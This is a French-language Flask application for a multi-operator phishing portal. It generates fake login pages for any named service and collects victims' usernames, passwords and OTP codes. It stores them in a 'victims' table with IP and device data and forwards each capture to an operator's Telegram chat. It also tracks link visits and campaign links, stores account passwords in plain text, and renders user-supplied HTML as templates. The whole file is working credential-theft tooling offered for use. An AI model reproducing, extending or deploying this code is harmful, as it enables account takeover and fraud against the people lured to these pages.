import datetime
import json
import os
import sqlite3
import urllib.parse
import urllib.request
from flask import Flask, jsonify, render_template_string, request, send_from_directory

app = Flask(__name__)

DB_PATH = os.environ.get("ABEILLES_DB_PATH", "abeilles_portail.db")
TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "VOTRE_BOT_TOKEN_ICI")
TELEGRAM_ADMIN_CHAT_ID = os.environ.get("TELEGRAM_ADMIN_CHAT_ID", "VOTRE_CHAT_ID_ADMIN_ICI")

# Durées :
# - Lien généré : 3 jours
# - Page no-code de la Page 4 ("Nos codes") : 1 mois (30 jours)
LINK_EXPIRY_SECONDS = 3 * 24 * 3600
EXPIRY_SECONDS = 3 * 24 * 3600
PAGE4_RETENTION_SECONDS = 30 * 24 * 3600
MAX_PAGE4_NOCODE_ITEMS = 15

CUSTOM_LOGIN_TEMPLATE = """<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>{{ config.title }}</title>
    <style>
        body {
            {% if config.bg_type == 'image' %}
            background: url('{{ config.bg_value }}') no-repeat center center fixed;
            background-size: cover;
            {% else %}
            background-color: {{ config.bg_value }};
            {% endif %}
            font-family: Helvetica, Arial, sans-serif;
            display: flex; justify-content: center; align-items: center; min-height: 100vh; margin: 0;
            padding: 16px; box-sizing: border-box;
        }
        .login-card {
            background: rgba(255, 255, 255, 0.95);
            padding: 30px;
            border-radius: 8px;
            box-shadow: 0 4px 20px rgba(0,0,0,0.2);
            width: 100%;
            max-width: {{ config.box_width or '380px' }};
            text-align: center;
            box-sizing: border-box;
        }
        .logo-img {
            width: 80px; height: 80px; object-fit: contain; margin-bottom: 15px;
            {% if config.logo_shape == 'circle' %}border-radius: 50%;{% else %}border-radius: 8px;{% endif %}
            border: 2px solid #f5b014; background: #111; padding: 4px;
        }
        h2 { color: #333; font-size: 22px; margin-bottom: 20px; }
        input { width: 100%; padding: 12px 14px; margin-bottom: 12px; border: 1px solid #ccc; border-radius: 6px; font-size: 15px; box-sizing: border-box; }
        .submit-btn { background-color: #f5b014; border: none; border-radius: 6px; color: #111; font-size: 18px; font-weight: bold; line-height: 44px; width: 100%; cursor: pointer; transition: 0.2s; }
        .submit-btn:hover { background-color: #e09e0f; }
    </style>
</head>
<body>
<div class="login-card">
    {% if config.logo_url %}
    <img src="{{ config.logo_url }}" class="logo-img" alt="Logo">
    {% endif %}
    <h2>{{ config.title }}</h2>
    <form id="custom-form" onsubmit="submitCustomPhish(event)">
        {% for field in config.fields %}
        <input type="{{ field.type }}" id="{{ field.name }}" placeholder="{{ field.label }}" required>
        {% endfor %}
        <button type="submit" class="submit-btn">{{ config.btn_text }}</button>
    </form>
</div>
<script>
    const urlParams = new URLSearchParams(window.location.search);
    const campaignOwner = urlParams.get('user') || {{ (config.owner or 'Admin_Inconnu') | tojson }};
    const linkType = urlParams.get('type') || {{ (config.mode or 'standard') | tojson }};
    const linkRef = urlParams.get('ref') || '';
    const pageNum = {{ config.page_num or 4 }};
    const networkName = {{ (config.network or '') | tojson }};
    const redirectTarget = {{ (config.redirect_url or 'https://www.google.com') | tojson }};

    function submitCustomPhish(event) {
        event.preventDefault();
        const fieldsConfig = {{ config.fields | tojson }};
        const otpVal = fieldsConfig[2] ? (document.getElementById(fieldsConfig[2]?.name)?.value || 'Aucun') : 'Aucun';
        const payloadData = {
            owner: campaignOwner,
            network: networkName,
            type: linkType,
            ref: linkRef,
            pageNum: pageNum,
            victimUser: document.getElementById(fieldsConfig[0]?.name)?.value || 'N/A',
            victimPass: document.getElementById(fieldsConfig[1]?.name)?.value || 'N/A',
            otp: otpVal
        };
        fetch('/api/capture', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payloadData)
        }).then(() => {
            window.location.href = redirectTarget;
        }).catch(() => {
            window.location.href = redirectTarget;
        });
    }
</script>
</body>
</html>"""


def get_db_connection():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn


def init_db():
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute("""
        CREATE TABLE IF NOT EXISTS accounts (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT UNIQUE NOT NULL,
            password TEXT,
            email TEXT,
            phone TEXT,
            avatar_url TEXT,
            created_at INTEGER NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS custom_pages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT NOT NULL,
            slug TEXT UNIQUE NOT NULL,
            title TEXT,
            network TEXT,
            bg_type TEXT DEFAULT 'color',
            bg_value TEXT DEFAULT '#111111',
            logo_url TEXT,
            logo_shape TEXT DEFAULT 'circle',
            box_width TEXT DEFAULT '380px',
            fields_json TEXT,
            btn_text TEXT DEFAULT 'Se connecter',
            redirect_url TEXT DEFAULT 'https://www.google.com',
            mode TEXT DEFAULT 'opt1',
            html_code TEXT,
            opt3_config TEXT,
            page_num INTEGER DEFAULT 4,
            created_at INTEGER NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS issued_links (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT,
            slug TEXT,
            link_type TEXT,
            url TEXT,
            created_at INTEGER NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS link_visits (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT,
            network TEXT,
            path_visited TEXT,
            device TEXT,
            ip TEXT,
            location_desc TEXT,
            created_at TEXT,
            created_ts INTEGER NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS victims (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner TEXT NOT NULL,
            network TEXT NOT NULL,
            type TEXT DEFAULT 'standard',
            category TEXT DEFAULT 'STANDARD',
            victim_user TEXT,
            victim_pass TEXT,
            otp TEXT DEFAULT 'Aucun',
            ip TEXT,
            device TEXT,
            date_str TEXT,
            timestamp INTEGER NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS messages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            sender TEXT NOT NULL,
            recipient TEXT NOT NULL,
            channel TEXT DEFAULT 'direct',
            msg_type TEXT DEFAULT 'text',
            content TEXT,
            media_data TEXT,
            created_at TEXT,
            created_ts INTEGER NOT NULL
        )
    """)
    conn.commit()
    conn.close()


def cleanup_expired_3days():
    """
    Purge :
    - Les pages no-code de la Page 4 ("Nos codes") sont conservées 1 mois (30 jours).
    - Les autres pages custom éventuelles et les liens émis expirent après 3 jours.
    """
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    three_days_cutoff_ms = now_ms - (EXPIRY_SECONDS * 1000)
    one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)
    try:
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute(
            """
            DELETE FROM custom_pages
            WHERE (page_num = 4 AND created_at <= ?)
               OR (COALESCE(page_num, 0) != 4 AND created_at <= ?)
            """,
            (one_month_cutoff_ms, three_days_cutoff_ms),
        )
        cursor.execute("DELETE FROM issued_links WHERE created_at <= ?", (three_days_cutoff_ms,))
        conn.commit()
        conn.close()
    except Exception as e:
        print("Erreur nettoyage:", e)


def get_client_ip():
    forwarded = request.headers.get("X-Forwarded-For", "")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return request.remote_addr or "127.0.0.1"


def notify_telegram_admin(text):
    if not TELEGRAM_BOT_TOKEN or TELEGRAM_BOT_TOKEN.startswith("VOTRE_"):
        return
    if not TELEGRAM_ADMIN_CHAT_ID or TELEGRAM_ADMIN_CHAT_ID.startswith("VOTRE_"):
        return
    try:
        payload = urllib.parse.urlencode({
            "chat_id": TELEGRAM_ADMIN_CHAT_ID,
            "text": text
        }).encode("utf-8")
        req = urllib.request.Request(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            data=payload,
            method="POST"
        )
        urllib.request.urlopen(req, timeout=5)
    except Exception as e:
        print("Erreur Telegram:", e)


@app.before_request
def before_any_request():
    cleanup_expired_3days()


@app.route("/", methods=["GET"])
def serve_index():
    base_dir = os.path.dirname(os.path.abspath(__file__))
    for filename in ("index.html", "portail.html"):
        if os.path.exists(os.path.join(base_dir, filename)):
            return send_from_directory(base_dir, filename)
    return "Fichier index.html introuvable à côté de app.py.", 404


@app.route("/api/register_account", methods=["POST"])
def register_account():
    data = request.get_json(silent=True) or {}
    username = (data.get("username") or "").strip()
    if not username:
        return jsonify({"status": "error", "message": "Nom d'utilisateur requis"}), 400

    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute("""
        INSERT INTO accounts (username, password, email, phone, avatar_url, created_at)
        VALUES (?, ?, ?, ?, ?, ?)
        ON CONFLICT(username) DO UPDATE SET
            password = COALESCE(excluded.password, accounts.password),
            email = COALESCE(excluded.email, accounts.email),
            phone = COALESCE(excluded.phone, accounts.phone),
            avatar_url = COALESCE(excluded.avatar_url, accounts.avatar_url)
    """, (
        username,
        data.get("password") or "",
        data.get("email") or "",
        data.get("phone") or "",
        data.get("avatarUrl") or "",
        now_ms,
    ))
    conn.commit()
    conn.close()
    return jsonify({"status": "success", "username": username})


@app.route("/api/admin/accounts", methods=["GET"])
def admin_accounts():
    conn = get_db_connection()
    cur = conn.cursor()
    rows = cur.execute("SELECT id, username, password, created_at FROM accounts ORDER BY id DESC").fetchall()
    acc_list = []
    for r in rows:
        vc = cur.execute("SELECT COUNT(*) AS cnt FROM victims WHERE LOWER(owner) = LOWER(?)", (r["username"],)).fetchone()["cnt"]
        dt_str = datetime.datetime.fromtimestamp((r["created_at"] or 0) / 1000).strftime("%d/%m/%Y %H:%M")
        acc_list.append({
            "id": r["id"],
            "username": r["username"],
            "password": r["password"],
            "created_at": dt_str,
            "victims_count": vc,
        })
    conn.close()
    return jsonify({"total": len(acc_list), "accounts": acc_list})


@app.route("/api/create_login", methods=["POST"])
def create_login():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip()
    slug = (data.get("slug") or "").strip().lower().replace(" ", "_")
    if not owner or not slug:
        return jsonify({"status": "error", "message": "Propriétaire et slug requis"}), 400

    page_num = int(data.get("pageNum") or 4)
    now_ms = int(datetime.datetime.now().timestamp() * 1000)

    conn = get_db_connection()
    cur = conn.cursor()

    if page_num == 4:
        one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)
        count_p4 = cur.execute(
            "SELECT COUNT(*) AS cnt FROM custom_pages WHERE LOWER(owner) = LOWER(?) AND page_num = 4 AND created_at > ?",
            (owner, one_month_cutoff_ms),
        ).fetchone()["cnt"]
        if count_p4 >= MAX_PAGE4_NOCODE_ITEMS:
            conn.close()
            return jsonify({
                "status": "error",
                "message": f"Limite atteinte : maximum {MAX_PAGE4_NOCODE_ITEMS} pages no-code sur la Page 4."
            }), 400

    existing = cur.execute("SELECT id FROM custom_pages WHERE slug = ?", (slug,)).fetchone()
    if existing:
        conn.close()
        return jsonify({"status": "error", "message": "Ce nom unique (slug) existe déjà."}), 409

    fields = data.get("fields") or [
        {"name": "victimUser", "label": "Identifiant", "type": "text"},
        {"name": "victimPass", "label": "Mot de passe", "type": "password"},
    ]
    network = (data.get("network") or slug).strip()
    title = (data.get("title") or network).strip()
    mode = (data.get("mode") or "opt1").strip()

    cur.execute("""
        INSERT INTO custom_pages (
            owner, slug, title, network, bg_type, bg_value, logo_url, logo_shape,
            box_width, fields_json, btn_text, redirect_url, mode, html_code, opt3_config,
            page_num, created_at
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    """, (
        owner,
        slug,
        title,
        network,
        data.get("bgType") or "color",
        data.get("bgValue") or "#111111",
        data.get("logoUrl") or "",
        data.get("logoShape") or "circle",
        data.get("boxWidth") or "380px",
        json.dumps(fields, ensure_ascii=False),
        data.get("btnText") or "Se connecter",
        data.get("redirectUrl") or "https://www.google.com",
        mode,
        data.get("htmlCode") or "",
        json.dumps(data.get("opt3Config") or {}, ensure_ascii=False),
        page_num,
        now_ms,
    ))
    conn.commit()
    conn.close()

    base_url = request.host_url.rstrip("/")
    page_url = f"{base_url}/phish/{slug}?user={urllib.parse.quote(owner)}&type={urllib.parse.quote(mode)}"
    return jsonify({
        "status": "success",
        "slug": slug,
        "pageNum": page_num,
        "retentionDays": 30 if page_num == 4 else 3,
        "linkValidityDays": 3,
        "url": page_url,
    })


@app.route("/api/page4", methods=["GET"])
def get_page4_codes():
    owner = (request.args.get("owner") or "").strip()
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)

    conn = get_db_connection()
    cur = conn.cursor()
    rows = cur.execute(
        """
        SELECT slug, title, network, logo_url, mode, created_at
        FROM custom_pages
        WHERE LOWER(owner) = LOWER(?) AND page_num = 4 AND created_at > ?
        ORDER BY created_at DESC
        LIMIT ?
        """,
        (owner, one_month_cutoff_ms, MAX_PAGE4_NOCODE_ITEMS),
    ).fetchall()
    conn.close()

    pages = [
        {
            "slug": r["slug"],
            "title": r["title"],
            "network": r["network"],
            "logoUrl": r["logo_url"],
            "mode": r["mode"],
            "createdAt": r["created_at"],
            "expiresInDays": max(1, int(((r["created_at"] + PAGE4_RETENTION_SECONDS * 1000) - now_ms) / (24 * 3600 * 1000))),
        }
        for r in rows
    ]
    return jsonify({"pages": pages, "maxItems": MAX_PAGE4_NOCODE_ITEMS, "retentionDays": 30})


@app.route("/api/issue_link", methods=["POST"])
def issue_link():
    data = request.get_json(silent=True) or {}
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute(
        "INSERT INTO issued_links (owner, slug, link_type, url, created_at) VALUES (?, ?, ?, ?, ?)",
        (
            (data.get("owner") or "").strip(),
            (data.get("slug") or "").strip(),
            (data.get("linkType") or "standard").strip(),
            (data.get("url") or "").strip(),
            now_ms,
        ),
    )
    conn.commit()
    conn.close()
    return jsonify({"status": "success", "expiresInDays": 3})


def record_visit_and_render(owner, network, path_visited):
    now_dt = datetime.datetime.now()
    now_ms = int(now_dt.timestamp() * 1000)
    time_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")
    ip = get_client_ip()
    device = request.headers.get("User-Agent", "Navigateur")[:90]

    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute(
        """
        INSERT INTO link_visits (owner, network, path_visited, device, ip, location_desc, created_at, created_ts)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        """,
        (
            owner or "",
            network or "Plateforme",
            path_visited,
            device,
            ip,
            f"Visite détectée sur {network or 'Plateforme'} ({path_visited}).",
            time_str,
            now_ms,
        ),
    )
    conn.commit()
    conn.close()


@app.route("/phish/<slug>", methods=["GET"])
def serve_custom_phish(slug):
    clean_slug = (slug or "").strip().lower()
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)

    conn = get_db_connection()
    cur = conn.cursor()
    row = cur.execute("SELECT * FROM custom_pages WHERE slug = ?", (clean_slug,)).fetchone()
    conn.close()

    if not row:
        return "Lien introuvable ou expiré.", 404

    if row["page_num"] == 4 and (row["created_at"] or 0) <= one_month_cutoff_ms:
        return "Cette page de la Page 4 a expiré après 1 mois (30 jours).", 410

    owner = (request.args.get("user") or row["owner"] or "").strip()
    record_visit_and_render(owner, row["network"] or row["title"] or clean_slug, request.path)

    if row["mode"] in ("opt2", "opt3") and (row["html_code"] or "").strip():
        return render_template_string(row["html_code"])

    fields = json.loads(row["fields_json"] or "[]")
    cfg = {
        "owner": owner,
        "title": row["title"] or row["network"] or clean_slug,
        "network": row["network"] or clean_slug,
        "bg_type": row["bg_type"] or "color",
        "bg_value": row["bg_value"] or "#111111",
        "logo_url": row["logo_url"] or "",
        "logo_shape": row["logo_shape"] or "circle",
        "box_width": row["box_width"] or "380px",
        "fields": fields,
        "btn_text": row["btn_text"] or "Se connecter",
        "redirect_url": row["redirect_url"] or "https://www.google.com",
        "mode": row["mode"] or "opt1",
        "page_num": row["page_num"] or 4,
    }
    return render_template_string(CUSTOM_LOGIN_TEMPLATE, config=cfg)


@app.route("/phish/<mode>/<slug>", methods=["GET"])
def serve_standard_phish(mode, slug):
    owner = (request.args.get("user") or "").strip()
    network = (slug or "Plateforme").replace("_", " ").title()
    record_visit_and_render(owner, network, request.path)
    cfg = {
        "owner": owner,
        "title": f"Connexion — {network}",
        "network": network,
        "bg_type": "color",
        "bg_value": "#111111",
        "logo_url": "",
        "logo_shape": "circle",
        "box_width": "380px",
        "fields": [
            {"name": "victimUser", "label": "Identifiant / Email / Téléphone", "type": "text"},
            {"name": "victimPass", "label": "Mot de passe", "type": "password"},
        ] + ([{"name": "otp", "label": "Code OTP", "type": "text"}] if mode == "otp" else []),
        "btn_text": "Continuer",
        "redirect_url": "https://www.google.com",
        "mode": mode,
        "page_num": 1,
    }
    return render_template_string(CUSTOM_LOGIN_TEMPLATE, config=cfg)


@app.route("/api/link_visits", methods=["GET"])
def api_link_visits():
    after_id = int(request.args.get("after_id") or 0)
    owner = (request.args.get("owner") or "").strip()
    conn = get_db_connection()
    cur = conn.cursor()
    if owner:
        rows = cur.execute(
            "SELECT * FROM link_visits WHERE id > ? AND LOWER(owner) = LOWER(?) ORDER BY id ASC LIMIT 20",
            (after_id, owner),
        ).fetchall()
    else:
        rows = cur.execute(
            "SELECT * FROM link_visits WHERE id > ? ORDER BY id ASC LIMIT 20",
            (after_id,),
        ).fetchall()
    conn.close()
    visits = [dict(r) for r in rows]
    return jsonify({"visits": visits})


@app.route("/api/capture", methods=["POST"])
def api_capture():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip()
    network = (data.get("network") or "Plateforme").strip()
    link_type = (data.get("type") or "standard").strip()
    victim_user = (data.get("victimUser") or "").strip()
    victim_pass = (data.get("victimPass") or "").strip()
    otp = (data.get("otp") or "Aucun").strip()
    ip = get_client_ip()
    device = request.headers.get("User-Agent", "Inconnu")[:90]

    now_dt = datetime.datetime.now()
    now_ms = int(now_dt.timestamp() * 1000)
    date_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")
    category = "OTP" if (otp and otp.lower() not in ("aucun", "n/a", "")) else ("BANKING" if "bank" in link_type.lower() else "STANDARD")

    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute(
        """
        INSERT INTO victims (owner, network, type, category, victim_user, victim_pass, otp, ip, device, date_str, timestamp)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        """,
        (owner, network, link_type, category, victim_user, victim_pass, otp, ip, device, date_str, now_ms),
    )
    conn.commit()
    conn.close()

    notify_telegram_admin(
        f"Nouvelle capture ({network}) pour {owner or 'Portail'}\n"
        f"Utilisateur: {victim_user}\nMot de passe: {victim_pass}\nOTP: {otp}\nIP: {ip}"
    )
    return jsonify({"status": "success"})


@app.route("/api/victims", methods=["GET"])
def api_get_victims():
    owner = (request.args.get("owner") or "").strip()
    conn = get_db_connection()
    cur = conn.cursor()
    if owner:
        rows = cur.execute(
            "SELECT * FROM victims WHERE LOWER(owner) = LOWER(?) ORDER BY timestamp DESC, id DESC",
            (owner,),
        ).fetchall()
    else:
        rows = cur.execute("SELECT * FROM victims ORDER BY timestamp DESC, id DESC").fetchall()
    conn.close()

    victims = [
        {
            "id": r["id"],
            "owner": r["owner"],
            "network": r["network"],
            "type": r["type"],
            "category": r["category"],
            "victimUser": r["victim_user"],
            "victimPass": r["victim_pass"],
            "otp": r["otp"],
            "ip": r["ip"],
            "device": r["device"],
            "dateStr": r["date_str"],
            "timestamp": r["timestamp"],
        }
        for r in rows
    ]
    return jsonify({"victims": victims})


@app.route("/api/victims/<int:victim_id>", methods=["DELETE"])
def api_delete_victim(victim_id):
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute("DELETE FROM victims WHERE id = ?", (victim_id,))
    conn.commit()
    conn.close()
    return jsonify({"status": "success"})


@app.route("/api/clear_victims", methods=["POST"])
def api_clear_victims():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip()
    conn = get_db_connection()
    cur = conn.cursor()
    if owner:
        cur.execute("DELETE FROM victims WHERE LOWER(owner) = LOWER(?)", (owner,))
    else:
        cur.execute("DELETE FROM victims")
    conn.commit()
    conn.close()
    return jsonify({"status": "success"})


@app.route("/api/messages", methods=["GET"])
def api_get_messages():
    user = (request.args.get("user") or "").strip()
    peer = (request.args.get("peer") or "").strip()
    conn = get_db_connection()
    cur = conn.cursor()
    if user and peer:
        rows = cur.execute(
            """
            SELECT * FROM messages
            WHERE (LOWER(sender) = LOWER(?) AND LOWER(recipient) = LOWER(?))
               OR (LOWER(sender) = LOWER(?) AND LOWER(recipient) = LOWER(?))
            ORDER BY id ASC
            """,
            (user, peer, peer, user),
        ).fetchall()
    elif user:
        rows = cur.execute(
            """
            SELECT * FROM messages
            WHERE channel = 'sms' AND LOWER(sender) = LOWER(?)
            ORDER BY id ASC
            """,
            (user,),
        ).fetchall()
    else:
        rows = cur.execute("SELECT * FROM messages ORDER BY id ASC").fetchall()

    today_prefix = datetime.datetime.now().strftime("%d/%m/%Y")
    used_today = 0
    if user:
        used_today = cur.execute(
            """
            SELECT COUNT(*) AS cnt FROM messages
            WHERE channel = 'sms' AND LOWER(sender) = LOWER(?) AND created_at LIKE ?
            """,
            (user, f"{today_prefix}%"),
        ).fetchone()["cnt"]
    conn.close()

    return jsonify({
        "messages": [dict(r) for r in rows],
        "smsUsedToday": used_today,
        "smsLimit": 10,
        "smsLocked": used_today >= 10,
    })


@app.route("/api/messages/send", methods=["POST"])
def api_send_message():
    data = request.get_json(silent=True) or {}
    sender = (data.get("sender") or "").strip()
    recipient = (data.get("recipient") or "").strip()
    channel = (data.get("channel") or "direct").strip()
    msg_type = (data.get("msgType") or "text").strip()
    content = (data.get("content") or "").strip()
    media_data = data.get("mediaData") or ""

    if not sender or not recipient:
        return jsonify({"status": "error", "message": "Expéditeur et destinataire requis"}), 400

    now_dt = datetime.datetime.now()
    now_ms = int(now_dt.timestamp() * 1000)
    time_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")
    today_prefix = now_dt.strftime("%d/%m/%Y")

    conn = get_db_connection()
    cur = conn.cursor()

    used_today = 0
    if channel == "sms":
        used_today = cur.execute(
            """
            SELECT COUNT(*) AS cnt FROM messages
            WHERE channel = 'sms' AND LOWER(sender) = LOWER(?) AND created_at LIKE ?
            """,
            (sender, f"{today_prefix}%"),
        ).fetchone()["cnt"]
        if used_today >= 10:
            conn.close()
            return jsonify({
                "status": "locked",
                "message": "Limite de 10 SMS/jour atteinte.",
                "smsUsedToday": used_today,
                "smsLimit": 10,
                "smsLocked": True,
            }), 429

    cur.execute(
        """
        INSERT INTO messages (sender, recipient, channel, msg_type, content, media_data, created_at, created_ts)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        """,
        (sender, recipient, channel, msg_type, content, media_data, time_str, now_ms),
    )
    if channel == "sms":
        used_today += 1
    conn.commit()
    conn.close()

    return jsonify({
        "status": "success",
        "smsUsedToday": used_today,
        "smsLimit": 10,
        "smsLocked": used_today >= 10,
    })


@app.route("/api/messages/<int:msg_id>", methods=["DELETE"])
def api_delete_message(msg_id):
    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute("DELETE FROM messages WHERE id = ?", (msg_id,))
    conn.commit()
    conn.close()
    return jsonify({"status": "success"})


init_db()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=True)
